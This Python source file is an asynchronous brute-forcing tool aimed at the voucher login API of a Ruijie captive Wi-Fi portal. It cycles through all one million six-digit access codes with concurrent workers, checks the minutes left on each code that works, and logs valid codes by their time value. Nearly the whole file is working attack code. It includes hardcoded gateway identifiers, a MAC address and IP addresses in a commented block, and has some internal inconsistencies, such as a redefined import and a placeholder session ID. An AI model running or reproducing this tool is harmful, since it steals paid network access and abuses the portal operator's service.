
#!/usr/bin/env python3
import aiohttp
import asyncio
import time
import json
import random
import re

from pathlib import Path
from urllib.parse import urlparse, parse_qs
from getparams  import get_params
# === Configuration ===
BATCH_SIZE    = 10000
NUM_WORKERS   = 20  # Renamed from NUM_THREADS for clarity
PAUSE_SECONDS = 10

TRIED_FILE    = "tried_codes_termux_async.txt"
VALID_FILE    = "valid_codes_termux_async.txt"
RESUME_FILE   = "resume_async.json"

JOB_QUEUE     = asyncio.Queue()
LOCK          = asyncio.Lock()
STOP_EVENT    = asyncio.Event()

TOTAL_TESTED  = 0
START_TIME    = time.time()

PARAMS = get_params()
# === Helper functions ===

async def get_params(session, initial_url="http://neverssl.com/", timeout=10):
    """
    Asynchronously trigger captive portal redirect and extract query parameters
    needed for session ID fetching.
    """
    try:
        # Step 1: request with redirects allowed
        async with session.get(initial_url, allow_redirects=False, timeout=timeout) as resp:
            # Step 2: try Location header first (from final redirected URL)
            loc = str(resp.url)
            
            if not loc or loc == initial_url:
                # fallback: look inside HTML/JS body for self.location.href
                body = await resp.text()
                m = re.search(r"self\.location\.href='([^']+)'", body)
                if m:
                    loc = m.group(1)
            #print(loc)

            if not loc or loc == initial_url:
                print(f"[!] Could not find redirect URL (status {resp.status})")
                return None

            # Step 3: parse query params into dict
            parsed = urlparse(loc)
            params = {k: v[0] for k, v in parse_qs(parsed.query).items()}
            return params

    except (aiohttp.ClientError, asyncio.TimeoutError) as e:
        print(f"[!] get_params failed: {e}")
        return None

async def get_session_id(
    session,
    base_url="https://portal-as.ruijienetworks.com/api/auth/wifidog",
    params=PARAMS,
    timeout=5
):
    # known params for bokone router
    '''if params is None:
        params = {
            "stage": "portal", "gw_id": "105f026ee036", "gw_sn": "H1TA0MA002225",
            "gw_address": "192.168.60.1", "gw_port": "2060", "ip": "192.168.60.91",
            "mac": "0a:ae:ab:32:25:59", "slot_num": "10", "nasip": "192.168.1.238",
            "ssid": "VLAN60", "ustate": "0", "mac_req": "1",
            "url": "http://neverssl.com/", "chap_id": r"\113",
            "chap_challenge": r"\147\376\161\065\307\275\375\130\003\373\360\201\223\357\120\223"
        }'''

    try:
        async with session.get(base_url, params=PARAMS, allow_redirects=False, timeout=timeout) as resp:
            #print(params)
            if resp.status == 302:
                loc = resp.headers.get("Location", "")
                parsed = urlparse(loc)
                sid = parse_qs(parsed.query).get("sessionId", [None])[0]
                return sid
            print(f"[!] Unexpected status: {resp.status}")
    except (aiohttp.ClientError, asyncio.TimeoutError) as e:
        print(f"[!] get_session_id failed: {e}")
    return None

def input_session_id():
    text = input("[?] Enter session ID or URL: ").strip()
    if len(text) == 32:
        return text
    match = re.search(r"sessionId=([A-Za-z0-9]+)", text)
    return match.group(1) if match else None

def load_set(fname):
    p = Path(fname)
    if p.exists():
        return set(p.read_text().splitlines())
    return set()

async def append_line(fname, code):
    async with LOCK:
        with open(fname, "a") as f:
            f.write(code + "\n")

async def log_valid_code(code, f_name):
    file_name = f"{f_name}_valid_codes.txt"
    await append_line(file_name, str(code))

def load_resume():
    p = Path(RESUME_FILE)
    return json.loads(p.read_text()).get("tested", 0) if p.exists() else 0

def save_resume(tested):
    # This is a quick operation, so running it synchronously is fine.
    with open(RESUME_FILE, "w") as f:
        json.dump({"tested": tested}, f)

async def get_balance_minutes(session, session_id):
    BALANCE_API = "https://portal-as.ruijienetworks.com/api/macc2/balance/getBalance/"
    try:
        async with session.get(BALANCE_API + session_id, timeout=5) as resp:
            resp.raise_for_status()
            data = await resp.json()
            return data.get("result", {}).get("totalMinutes")
    except (aiohttp.ClientError, asyncio.TimeoutError) as e:
        print(f"[!] get_balance failed: {e}")
    return None

# === Worker Task ===

async def worker(session, params, headers):
    global TOTAL_TESTED
    while not STOP_EVENT.is_set():
        try:
            # Get a job from the queue
            code = await JOB_QUEUE.get()
            
            sid = await get_session_id(session, params=PARAMS)
            if not sid:
                JOB_QUEUE.task_done()
                continue
            
            payload = {"accessCode": code, "sessionId": sid, "apiVersion": 1}

            try:
                #print(f'trying {code}')
                api_url = "http://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US"
                async with session.post(api_url, headers=headers, json=payload, timeout=5) as resp:
                    data = await resp.json()
                    success = data.get("success", False)
                    msg = data.get("message", "").lower()
                    #print(code, msg)
                    async with LOCK:
                        TOTAL_TESTED += 1

                    if "session" in msg:
                        print("[!] Session expired or invalid")
                        STOP_EVENT.set()

                    if success:
                        print(success)
                        mins = await get_balance_minutes(session, sid) or 0
                        hours = mins // 60
                        days = hours // 24
                        
                        time_str = f"{mins}_mins"
                        if hours > 0:
                            time_str = f"{hours}_hours"
                        if days > 0:
                            time_str = f"{days}_days"
                            
                        print(f"[+] VALID {code} → {time_str}")
                        await log_valid_code(code, time_str)
                    else:
                        await append_line(TRIED_FILE, code)

            except (aiohttp.ClientError, asyncio.TimeoutError, json.JSONDecodeError) as e:
                print(f"[!] Error with code {code}: {e}")
            finally:
                JOB_QUEUE.task_done()
        except asyncio.CancelledError:
            break

# === Batch & Progress ===

def prepare_batch(tried, valid):
    # This is CPU-bound and doesn't need to be async
    all_codes = [f"{i:06d}" for i in range(1_000_000)]
    random.shuffle(all_codes)
    count = 0
    for code in all_codes:
        if code not in tried and code not in valid:
            JOB_QUEUE.put_nowait(code)
            count += 1
            if count >= BATCH_SIZE:
                break

def print_progress(batch, tried, valid):
    elapsed = time.time() - START_TIME
    rate = TOTAL_TESTED / elapsed if elapsed else 0
    remaining = 1_000_000 - (len(tried) + len(valid))
    eta_seconds = remaining / rate if rate else 0
    eta_minutes = eta_seconds / 60
    print(
        f"\n[#] Batch {batch} done | Tested: {TOTAL_TESTED} | {rate:.1f}/s | "
        f"ETA: {eta_minutes:.2f}m | Valid: {len(valid)}\n"
    )

# === Main ===

async def main():
    tried = load_set(TRIED_FILE)
    valid = load_set(VALID_FILE)
    resume_count = load_resume()

    async with aiohttp.ClientSession() as session:
        params = await get_params(session)
        # sid = await get_session_id(session) or input_session_id()
        sid = 1 # Using a placeholder like the original script
        if not sid:
            print("[!] No session ID, exiting")
            return

        headers = {
            "Content-Type": "application/json",
            "Origin": "http://portal-as.ruijienetworks.com",
            "Referer": f"http://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?sessionId={sid}"
        }

        batch = 1
        while not STOP_EVENT.is_set() and (len(tried) + len(valid)) < 1_000_000:
            print(f"[*] Started batch {batch}.")
            prepare_batch(tried, valid)
            print(f"[*] Cracking the portal with {JOB_QUEUE.qsize()} codes...")

            tasks = []
            for _ in range(NUM_WORKERS):
                task = asyncio.create_task(worker(session, params, headers))
                tasks.append(task)
            
            # Wait for the queue to be processed
            await JOB_QUEUE.join()

            # Cancel the worker tasks
            for task in tasks:
                task.cancel()
            
            # Wait for tasks to finish cancellation
            await asyncio.gather(*tasks, return_exceptions=True)
            
            # Update tried and valid sets for the next batch
            tried.update(load_set(TRIED_FILE))
            valid.update(load_set(VALID_FILE))

            save_resume(resume_count + TOTAL_TESTED)
            print_progress(batch, tried, valid)
            
            if not STOP_EVENT.is_set():
                print(f"[*] Sleeping {PAUSE_SECONDS}s\n")
                await asyncio.sleep(PAUSE_SECONDS)

            batch += 1

    print("[✓] All done")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] GoodBye!")
